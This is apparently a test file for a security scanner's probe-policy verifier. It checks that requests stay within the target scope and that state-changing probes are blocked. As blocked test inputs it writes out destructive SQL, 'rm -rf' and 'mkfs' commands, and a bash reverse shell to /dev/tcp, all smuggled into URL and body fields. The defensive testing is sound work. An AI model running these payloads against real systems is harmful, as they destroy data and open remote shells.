import {
	describe,
	expect,
	it,
} from "bun:test";

import {
	type HttpRequestSpec,
	type TargetScope,
} from "@/types/index.ts";
import {
	assertProbePolicy,
	DestructivePayloadError,
	ProbePolicyError,
	resolveRequestCapKey,
	ScopeViolationError,
} from "@/verifier/index.ts";



const scope: TargetScope = {
	rawTarget: "https://app.test",
	allowedHosts: ["app.test"],
	allowedCidrs: [],
	allowedPorts: [443],
	allowSubdomains: false,
};
const request: HttpRequestSpec = { method: "GET", url: "https://app.test/search?q=canary", headers: {} };



describe("unconditional probe policy", () => {
	it("allows benign read-only requests and ordinary search forms", () => {
		expect(assertProbePolicy(request, scope).hostname).toBe("app.test");
		expect(() => assertProbePolicy({ ...request, method: "POST", body: "q=difflux%22%27%3C%3E1" }, scope)).not.toThrow();
		expect(() => assertProbePolicy({ ...request, headers: { Authorization: "Bearer supplied-session" } }, scope)).not.toThrow();
	});

	it("skips content checks for relaxPolicy scopes but keeps scope enforcement", () => {
		const relaxed: TargetScope = { ...scope, relaxPolicy: true };
		expect(assertProbePolicy({ ...request, method: "DELETE", url: "https://app.test/delete/item" }, relaxed).hostname).toBe("app.test");
		expect(() => assertProbePolicy({ ...request, method: "POST", body: "username=demo&password=guess" }, relaxed)).not.toThrow();
		expect(() => assertProbePolicy({ ...request, url: "https://outside.test" }, relaxed)).toThrow(ScopeViolationError);
	});

	it("blocks state-changing methods, endpoints, actions, and method overrides", () => {
		for (const method of ["PUT", "PATCH", "DELETE"] as const) {
			expect(() => assertProbePolicy({ ...request, method }, scope)).toThrow(ProbePolicyError);
		}
		expect(() => assertProbePolicy({ ...request, url: "https://app.test/%64elete/item" }, scope)).toThrow("state-mutating endpoint");
		expect(() => assertProbePolicy({ ...request, body: "{\"action\":\"update\"}" }, scope)).toThrow("state-mutating action");
		expect(() => assertProbePolicy({ ...request, headers: { "x-http-method-override": "DELETE" } }, scope)).toThrow("method override");
	});

	it("rejects credential attempts in URL, form, JSON, and nested JSON fields", () => {
		for (const body of ["username=demo&password=guess", "{\"pwd\":\"guess\"}", "{\"auth\":{\"password\":\"guess\"}}", "user[password]=guess"]) {
			expect(() => assertProbePolicy({ ...request, method: "POST", body }, scope)).toThrow("credential submission");
		}
		expect(() => assertProbePolicy({ ...request, url: `${request.url}&%70assword=guess` }, scope)).toThrow("credential submission");
	});

	it("inspects encoded SQL in URLs, JSON bodies, and header values", () => {
		expect(() => assertProbePolicy({ ...request, url: `${request.url}%3BUPDATE%20items%20SET%20value=1` }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, method: "POST", body: "{\"q\":\"\\u0044ROP TABLE items\"}" }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, headers: { "X-Probe": "DELETE FROM items" } }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, url: `${request.url}%3BTRUNCATE%20TABLE%20items` }, scope)).toThrow(DestructivePayloadError);
	});

	it("blocks destructive OS commands and reverse-shell payloads across URL and body", () => {
		for (const payload of ["; rm -rf /tmp/a", "&& shutdown -h now", "| mkfs.ext4 /dev/sda", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"]) {
			expect(() => assertProbePolicy({ ...request, url: `${request.url}&cmd=${encodeURIComponent(payload)}` }, scope)).toThrow(DestructivePayloadError);
			expect(() => assertProbePolicy({ ...request, method: "POST", body: `cmd=${encodeURIComponent(payload)}` }, scope)).toThrow(DestructivePayloadError);
		}
	});

	it("retains host, port, protocol, and embedded-credential scope checks", () => {
		for (const url of ["https://outside.test", "https://app.test:8443", "ftp://app.test", "https://user:pass@app.test"]) {
			expect(() => assertProbePolicy({ ...request, url }, scope)).toThrow(ScopeViolationError);
		}
	});

	it("derives normalized endpoint and parameter cap keys from query, form, and JSON bodies", () => {
		const key = (url: string, body?: string, parameter?: string) => resolveRequestCapKey(new URL(url), body, parameter);
		expect(key("https://app.test/Users/42/Orders/550e8400-e29b-41d4-a716-446655440000/?id=1")).toEqual({ endpoint: "https://app.test/users/{id}/orders/{id}", parameter: "id" });
		expect(key("https://app.test/blob/0123456789abcdef0123/%73earch").endpoint).toBe("https://app.test/blob/{id}/search");
		expect(key("https://app.test/")).toEqual({ endpoint: "https://app.test/", parameter: "*" });
		expect(key("https://app.test/a?x=1&y=2").parameter).toBe("*");
		expect(key("https://app.test/a?x=1&y=2", undefined, " Y ").parameter).toBe("y");
		expect(key("https://app.test/a?x=1&y=2", undefined, "z").parameter).toBe("*");
		expect(key("https://app.test/a?x=1", undefined, "").parameter).toBe("x");
		expect(key("https://app.test/a", "user=bob&token=1", "token").parameter).toBe("token");
		expect(key("https://app.test/a", "{\"Name\":\"x\"}").parameter).toBe("name");
		expect(key("https://app.test/a", "[1,2]").parameter).toBe("*");
		expect(key("https://app.test/a", "{broken=1").parameter).toBe("{broken");
		expect(key("https://app.test/a", "plain text").parameter).toBe("*");
		expect(key("https://app.test/a?%2571=1").parameter).toBe("q");
	});
});
